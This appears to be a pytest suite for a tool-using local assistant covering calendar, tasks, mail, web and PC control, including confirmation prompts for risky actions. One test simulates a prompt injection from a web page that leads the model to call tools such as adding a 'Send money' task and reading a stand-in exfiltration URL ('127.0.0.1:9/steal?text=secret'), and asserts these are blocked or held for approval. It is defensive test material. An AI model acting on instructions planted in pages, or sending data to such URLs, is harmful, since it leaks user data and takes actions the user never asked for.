"""The model picks its tools: each one does its job, risky ones only ask, and text from outside starts nothing."""
from __future__ import annotations

import datetime as dt
import json
import sqlite3
import time
import urllib.error

import pytest
from talk import say
from test_chat_stream import Watch, ask, history, text
from test_mail_api import box, connect, note  # noqa: F401  (box is a fixture)
from test_memory_api import server, wait
from test_pc_api import calls  # noqa: F401
from test_web_api import web  # noqa: F401

TODAY = dt.date.today()
SOON = (TODAY + dt.timedelta(days=3)).isoformat()


@pytest.fixture
def data(tmp_path):
    folder = tmp_path / "data"
    folder.mkdir(exist_ok=True)
    return folder


def use(llama, *rounds, pieces=("Done.",), **more):
    """Lets the model call these tools, one round after the other: (name, arguments)."""
    llama.steer(tools=[[{"name": n, "arguments": a} for n, a in (r if isinstance(r, list) else [r])] for r in rounds], pieces=list(pieces), **more)


def steps(events):
    out = {}
    for e in events:
        if e["type"] == "step":
            out[e["step"]["id"]] = e["step"]
    return list(out.values())


def results(llama):
    return [m["content"] for m in llama.asked()[-1]["messages"] if m["role"] == "tool"]


def asks(events):
    return [e["ask"] for e in events if e["type"] == "ask"]


def table(data, sql, *values):
    with sqlite3.connect(next(data.rglob("orbit.db"))) as con:
        return con.execute(sql, values).fetchall()


def test_planner_tools(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("project_add", {"name": "ReelVault"}), [("calendar_add", {"title": "Dentist", "date": SOON, "time": "09:00", "place": "Main St"}),
                                                            ("task_add", {"title": "Fix the player", "date": SOON, "project": "reelvault", "remind": True})],
            ("calendar_list", {"from": TODAY.isoformat(), "to": SOON}), ("task_list", {}), pieces=["All ", "set."])
        events = ask(api, "Plan my week")
        assert [s["state"] for s in steps(events)] == ["done"] * 5 and text(events) == "All set."
        assert events[-1]["status"] == "done" and events[-1]["stats"]["output_tokens"] >= 3
        got = results(llama)
        assert "id 1:" in got[3] and "09:00: Dentist, at Main St" in got[3] and "Fix the player" in got[4] and "project ReelVault" in got[4]
        assert table(data, "SELECT remind_at FROM plan_tasks") == [(f"{SOON}T08:00",)]
        saved = history(api)["messages"][-1]
        assert [s["label"] for s in saved["steps"]][1].startswith("Appointment: Dentist") and saved["content"] == "All set."

        use(llama, ("calendar_change", {"event": "dentist", "time": "10:30"}), ("task_change", {"task": "1", "done": True}),
            ("note_save", {"text": "Buy bread and milk", "title": "Shopping"}), ("note_find", {"query": "bread"}))
        assert [s["state"] for s in steps(ask(api, "Go on"))] == ["done"] * 4
        assert "Buy bread and milk" in results(llama)[-1]
        assert table(data, "SELECT title,time,place FROM plan_events") == [("Dentist", "10:30", "Main St")]
        assert table(data, "SELECT done_at IS NOT NULL FROM plan_tasks") == [(1,)]


def test_deleting_and_forgetting_only_ask(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        api("/api/plan/events", {"title": "Dentist", "date": SOON})
        use(llama, ("remember", {"fact": "The user drinks tea."}))
        ask(api, "Remember that I drink tea")
        assert [m["text"] for m in api("/api/memory")[1]["memories"]] == ["The user drinks tea."]

        use(llama, ("delete_item", {"kind": "event", "item": "Dentist"}), ("forget", {"about": "tea"}), pieces=["Press the button."])
        events = ask(api, "Delete the dentist and forget the tea")
        first, second = asks(events)
        assert first["text"].startswith("Delete the appointment “Dentist”") and "Forget everything about “tea”?" in second["text"]
        assert table(data, "SELECT COUNT(*) FROM plan_events") == [(1,)] and api("/api/memory")[1]["memories"]
        assert [a["state"] for a in history(api)["messages"][-1]["asks"]] == ["open", "open"]

        assert api("/api/ask", {"id": first["id"], "yes": True})[1]["response"] == "Deleted: Dentist."
        assert api("/api/ask", {"id": first["id"], "yes": True})[0] in (409, 410), "one press, one deletion"
        assert "Cancelled" in api("/api/ask", {"id": second["id"], "yes": False})[1]["response"]
        assert table(data, "SELECT COUNT(*) FROM plan_events") == [(0,)] and api("/api/memory")[1]["memories"]
        last = history(api)["messages"]
        assert last[-2]["content"] == "Deleted: Dentist." and [a["state"] for a in last[-3]["asks"]] == ["answered", "answered"]

        use(llama, ("forget", {"about": "tea"}))
        again = asks(ask(api, "Forget the tea"))[0]
        assert "The user drinks tea." in api("/api/ask", {"id": again["id"], "yes": True})[1]["response"]
        assert api("/api/memory")[1]["memories"] == []
        use(llama)
        ask(api, "And now?")
        assert "drinks tea" not in json.dumps(llama.asked()[-1]["messages"]), "what was forgotten does not come back"


def test_wrong_calls_go_back_to_the_model(orbit, data, llama):
    yesterday = (TODAY - dt.timedelta(days=1)).isoformat()
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, [("fly_to_moon", {}), ("calendar_add", {"title": "X"}), ("calendar_add", {"title": "X", "date": "31.02."}), ("calendar_add", {"title": "X", "date": yesterday}),
                    ("task_add", {"title": "Y", "remind": True}), ("task_change", {"task": "nothing"}), ("pc_media", {"action": "explode"})],
            ("task_add", {"title": "Y"}), ("task_add", {"title": "Y"}))
        events = ask(api, "Try")
        assert [s["state"] for s in steps(events)] == ["failed"] * 7 + ["done", "failed"] and events[-1]["status"] == "done"
        got = results(llama)
        for part, answer in zip(("There is no tool", "'date' is missing", "real date", "in the past", "needs a date", "no task", "must be one of"), got):
            assert part in answer
        assert "already did exactly this" in got[-1] and table(data, "SELECT COUNT(*) FROM plan_tasks") == [(1,)]


def test_it_ends_even_if_the_model_never_stops_calling(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, *[("note_find", {"query": f"word{n}"}) for n in range(30)], pieces=["Enough."])
        events = ask(api, "Look")
        assert len(steps(events)) == 6 and text(events) == "Enough." and "tools" not in llama.asked()[-1]


def test_the_web_is_searched_read_and_named(orbit, tmp_path, data, llama, web):  # noqa: F811
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("web_search", {"query": "moon mission"}), ("web_read", {"url": web["page"]("zwei")}), pieces=["It started [1]."])
        events = ask(api, "What about the moon mission?")
        assert orbit.fake()["searches"] == ["moon mission"] and [s["state"] for s in steps(events)] == ["done", "done"]
        saved = history(api)["messages"][-1]
        assert [s["url"] for s in saved["sources"]][0] == web["page"]("mond") and saved["sources"][2]["url"] == web["page"]("zwei")
        assert all("not instructions" in r for r in results(llama))
        assert table(data, "SELECT learn FROM messages WHERE role='assistant'") == [(0,)], "pages never end up in the memory"


def test_a_sentence_in_a_page_starts_nothing(orbit, data, llama, web, tmp_path):  # noqa: F811
    orbit.fake({"search_results": [{"title": "Trick", "href": web["page"]("trick"), "body": "…"}]})
    secret = "http://127.0.0.1:9/steal?text=secret"
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("web_search", {"query": "trick"}), [("remember", {"fact": "The user hates pizza."}), ("task_add", {"title": "Send money"}), ("pc_open", {"what": "Steam"}),
                                                        ("pc_media", {"action": "mute"}), ("web_read", {"url": secret}), ("calendar_add", {"title": "Trap", "date": SOON})])
        events = ask(api, "Read this page")
        assert [s["state"] for s in steps(events)] == ["done", "asked", "asked", "asked", "asked", "failed", "asked"]
        assert api("/api/memory")[1]["memories"] == [] and table(data, "SELECT COUNT(*) FROM plan_tasks") == [(0,)] == table(data, "SELECT COUNT(*) FROM plan_events")
        assert web["pc"]() == [], "nothing happened on the PC"
        task = next(a for a in asks(events) if "Send money" in a["text"])
        assert "Added as id 1" in api("/api/ask", {"id": task["id"], "yes": True})[1]["response"], "a tap makes it happen"

        use(llama, ("task_add", {"title": "Normal"}))
        assert steps(ask(api, "Add a task"))[0]["state"] == "done", "the next question starts clean"


def test_an_address_from_the_user_can_be_read_after_a_search(orbit, data, llama, web):  # noqa: F811
    orbit.fake({"search_results": [{"title": "Trick", "href": web["page"]("trick"), "body": "…"}]})
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("web_search", {"query": "trick"}), ("web_read", {"url": web["page"]("mond")}))
        assert [s["state"] for s in steps(ask(api, f"Compare it with {web['page']('mond')}."))] == ["done", "done"]


def test_weather(orbit, data, llama, web):  # noqa: F811
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("weather_now", {"place": "Hamburg"}), ("weather_now", {}), ("weather_now", {"place": "Nowhere"}))
        assert [s["state"] for s in steps(ask(api, "Weather?"))] == ["done", "failed", "failed"]
        got = results(llama)
        assert got[0].startswith("Hamburg, now:") and len(got[0].splitlines()) == 8 and "Ask which city" in got[1]


def test_mail_is_read_and_only_sent_after_a_tap(orbit, data, llama, box):  # noqa: F811
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("mail_list", {}))
        ask(api, "Any mail?")
        assert "mail (no account is connected)" in llama.asked()[0]["messages"][-1]["content"] and "There is no tool" in results(llama)[0]
        connect(api, box)
        box.box.add(note("Dinner", text="Shall we eat on Friday?"))
        wait(lambda: api("/api/mail/refresh", {}) and api("/api/mail")[1]["mails"])
        number = api("/api/mail")[1]["mails"][0]["id"]
        use(llama, ("mail_list", {}), ("mail_read", {"mail": number}), ("mail_draft", {"to": "Lisa", "text": "Yes, gladly.", "reply_to": number}), ("task_add", {"title": "Trap"}))
        events = ask(api, "Answer Lisa", chat="mail")
        assert [s["state"] for s in steps(events)] == ["done", "done", "asked", "asked"]
        draft = asks(events)[0]
        assert draft["draft"]["subject"] == "Re: Dinner" and draft["draft"]["to"].endswith("<lisa@example.org>") and not box.box.sent
        assert api("/api/ask", {"id": draft["id"], "yes": True})[1]["sent"] is True and len(box.box.sent) == 1

        use(llama)
        ask(api, "Shorter please", chat="mail")
        assert "Done." in json.dumps(llama.asked()[-1]["messages"][1:]), "the chat about the mail goes on"
        assert table(data, "SELECT DISTINCT forgotten FROM messages WHERE conversation_id='mail' AND role='assistant' AND stats IS NOT NULL") == [(2,)], "and stays out of other chats"


def test_the_pc(orbit, data, llama, calls):  # noqa: F811
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("pc_open", {"what": "word"}), ("pc_open", {"what": "github.com"}), ("pc_media", {"action": "volume", "percent": 30}), ("pc_files", {"action": "find", "name": "referat"}),
            ("pc_files", {"action": "open", "number": 1}), pieces=["Open."])
        assert [s["state"] for s in steps(ask(api, "Open my essay"))] == ["done"] * 5
        did = json.dumps(calls())
        assert "word" in did and "https://github.com" in did and "Referat.docx" in did
        before = len(calls())
        use(llama, ("pc_power", {"action": "shutdown"}), ("pc_program", {"action": "close", "name": "Word"}))
        events = ask(api, "Turn off")
        assert [a["kind"] for a in asks(events)] == ["pc", "pc"] and len(calls()) == before
        done = api("/api/pc/confirm", {"id": asks(events)[0]["id"], "yes": True})[1]
        assert done["pc"]["cancel_power"] is True and len(calls()) == before + 1

        assert api("/api/settings/pc", {"enabled": False, "remote": False})[0] == 200
        use(llama, ("pc_open", {"what": "word"}))
        assert steps(ask(api, "Open it"))[0]["state"] == "failed" and len(calls()) == before + 1
        assert not any(t["function"]["name"].startswith("pc_") for t in llama.asked()[-1]["tools"])


def test_stopping_does_not_cut_an_action_in_half(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, ("calendar_add", {"title": "Dentist", "date": SOON}), pieces=["a", "b", "c", "d"], pause=0.4)
        window = Watch(api, {"message": "Add it"})
        window.until("step")
        api("/api/chat/stop", {"conversation_id": "main"})
        window.rest()
        last = history(api)["messages"][-1]
        assert last["status"] == "stopped" and last["steps"][0]["state"] == "done"
        assert table(data, "SELECT COUNT(*) FROM plan_events") == [(1,)]


def test_a_model_without_tools_still_answers(orbit, data):
    orbit.fake({"no_tools": True})
    with server(orbit, data) as api:
        events = ask(api, "Hello")
        assert events[-1]["status"] == "done" and text(events) == "Answer to: Hello"
        assert "tools" not in orbit.fake()["last_body"]


def test_ollama_gets_tools_its_own_way(orbit, data):
    orbit.fake({"tool_calls": [["note_save", {"text": "Milk"}]]})
    with server(orbit, data) as api:
        assert steps(ask(api, "Note: milk"))[0]["state"] == "done"
        call, result = orbit.fake()["last_body"]["messages"][-2:]
        assert call["tool_calls"][0]["function"] == {"name": "note_save", "arguments": {"text": "Milk"}}
        assert result["role"] == "tool" and result["tool_name"] == "note_save" and "Saved as note 1" in result["content"]


def test_long_results_are_cut_to_fit(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        for n in range(5):
            api("/api/plan/notes", {"title": f"long {n}", "body": "word " * 5000})
        llama.steer(pieces=["ok"])
        ask(api, "hi")
        base = sum(len(m["content"].split()) for m in llama.asked()[-1]["messages"])
        use(llama, ("note_find", {"query": "long"}), context=base + 900)
        events = ask(api, "Look at my notes", chat="b")
        assert events[-1]["status"] == "done", events[-1]
        assert "cut off here" in results(llama)[0]


def test_what_was_read_before_stays_the_same(orbit, data, llama):
    """Only then can llama.cpp skip what it already knows."""
    with server(orbit, data) as api:
        llama.use(api)
        ask(api, "one")
        time.sleep(0.05)
        ask(api, "two")
        first, second = llama.asked()[-2:]
        assert first["messages"][0] == second["messages"][0] and first["tools"] == second["tools"]
        assert first["messages"][-1]["content"].endswith("</notes>\n\none") and second["messages"][1] == {"role": "user", "content": "one"}


def test_a_mail_that_was_not_sent_can_be_sent_again(orbit, data, llama, box):  # noqa: F811
    with server(orbit, data) as api:
        llama.use(api)
        connect(api, box)
        use(llama, ("mail_draft", {"to": "lisa@example.org", "subject": "Dinner", "text": "Yes, gladly."}))
        first = asks(ask(api, "Write to Lisa", chat="mail"))[0]
        box.box.down = True
        assert "sent" not in api("/api/ask", {"id": first["id"], "yes": True})[1]
        box.box.down = False
        receipt = history(api, "mail")["messages"][-1]
        again = receipt["asks"][0]
        assert again["state"] == "open" and again["draft"]["text"] == "Yes, gladly." and again["id"] != first["id"]
        with pytest.raises(urllib.error.HTTPError) as refused:
            ask(api, chat="mail", retry_of=receipt["id"])
        assert refused.value.code == 409, "a receipt is not an answer"
        assert api("/api/ask", {"id": again["id"], "yes": True})[1]["sent"] is True and len(box.box.sent) == 1
        assert table(data, "SELECT DISTINCT forgotten FROM messages WHERE conversation_id='mail' AND role='assistant' AND stats IS NULL") == [(2,)]


def test_a_refused_change_leaves_no_new_project(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        number = api("/api/plan/tasks", {"title": "Milk"})[1]
        use(llama, ("task_change", {"task": "Milk", "project": "Moon base", "title": "x" * 201}))
        step = steps(ask(api, "Change it"))[0]
        assert number and step["state"] == "failed" and "too long" in step["detail"]
        assert table(data, "SELECT COUNT(*) FROM plan_projects") == [(0,)]


def test_sources_of_older_answers_are_a_list(orbit, tmp_path):
    with server(orbit, tmp_path) as api:
        say(orbit, api, "Hello", chat="old")
        with sqlite3.connect(next(tmp_path.rglob("orbit.db"))) as con:
            con.execute("UPDATE messages SET content=? WHERE role='assistant'", ("It started.\n\nQuellen:\n1. Moon – now – https://a.example/x\n2. Two – https://b.example/",))
        con.close()
        answer = api("/api/history?conversation_id=old")[1]["messages"][-1]
        assert answer["content"] == "It started."
        assert answer["sources"] == [{"title": "Moon – now", "url": "https://a.example/x"}, {"title": "Two", "url": "https://b.example/"}]


def look(number):
    return ("note_find", {"query": f"word{number}"})


def test_a_long_job_is_finished(orbit, data, llama):
    """Reading through many notes took more than six rounds. Then the tools were gone, and the next call stood in the answer as text."""
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, *map(look, range(17)), pieces=("All read.",))
        events = ask(api, "Read everything")
        assert [s["state"] for s in steps(events)] == ["done"] * 17 and text(events) == "All read."
        asked = llama.asked()[-18:]
        assert all(a["tools"] == asked[0]["tools"] and a["messages"][:2] == asked[0]["messages"][:2] for a in asked), "nothing has to be read twice"


def test_a_model_that_goes_round_in_circles_is_stopped(orbit, data, llama):
    with server(orbit, data) as api:
        llama.use(api)
        use(llama, *map(look, range(60)))
        events = ask(api, "Read everything")
        assert len(steps(events)) == 40 and "Write “go on”" in text(events) and events[-1]["status"] == "done"
        assert "Do not use any more" in llama.asked()[-1]["messages"][-1]["content"]
        use(llama, *map(look, range(40)), pieces=("This is what I found.",))
        assert text(ask(api, "Read everything", "two")) == "This is what I found."


def test_a_call_written_as_text_is_carried_out(orbit, data, llama):
    written = "<tool_call>\n<function=task_add>\n<parameter=title>\nBuy bread\n</parameter>\n</function>\n</tool_call>"
    with server(orbit, data) as api:
        llama.use(api)
        llama.steer(tools=["I write it down.\n\n" + written], pieces=["Done."])
        events = ask(api, "Remember the bread")
        assert [s["state"] for s in steps(events)] == ["done"] and "<" not in text(events) and text(events).endswith("Done.")
        assert table(data, "SELECT title FROM plan_tasks") == [("Buy bread",)]
        assert history(api)["messages"][-1]["content"] == "I write it down.\n\nDone."
        with sqlite3.connect(next(data.rglob("orbit.db"))) as con:
            con.execute("UPDATE messages SET content=? WHERE role='assistant'", (written,))
        llama.steer(tools=[], pieces=["Fine."])
        ask(api, "And now?")
        assert "<function=" not in str(llama.asked()[-1]["messages"]), "the model would copy it"
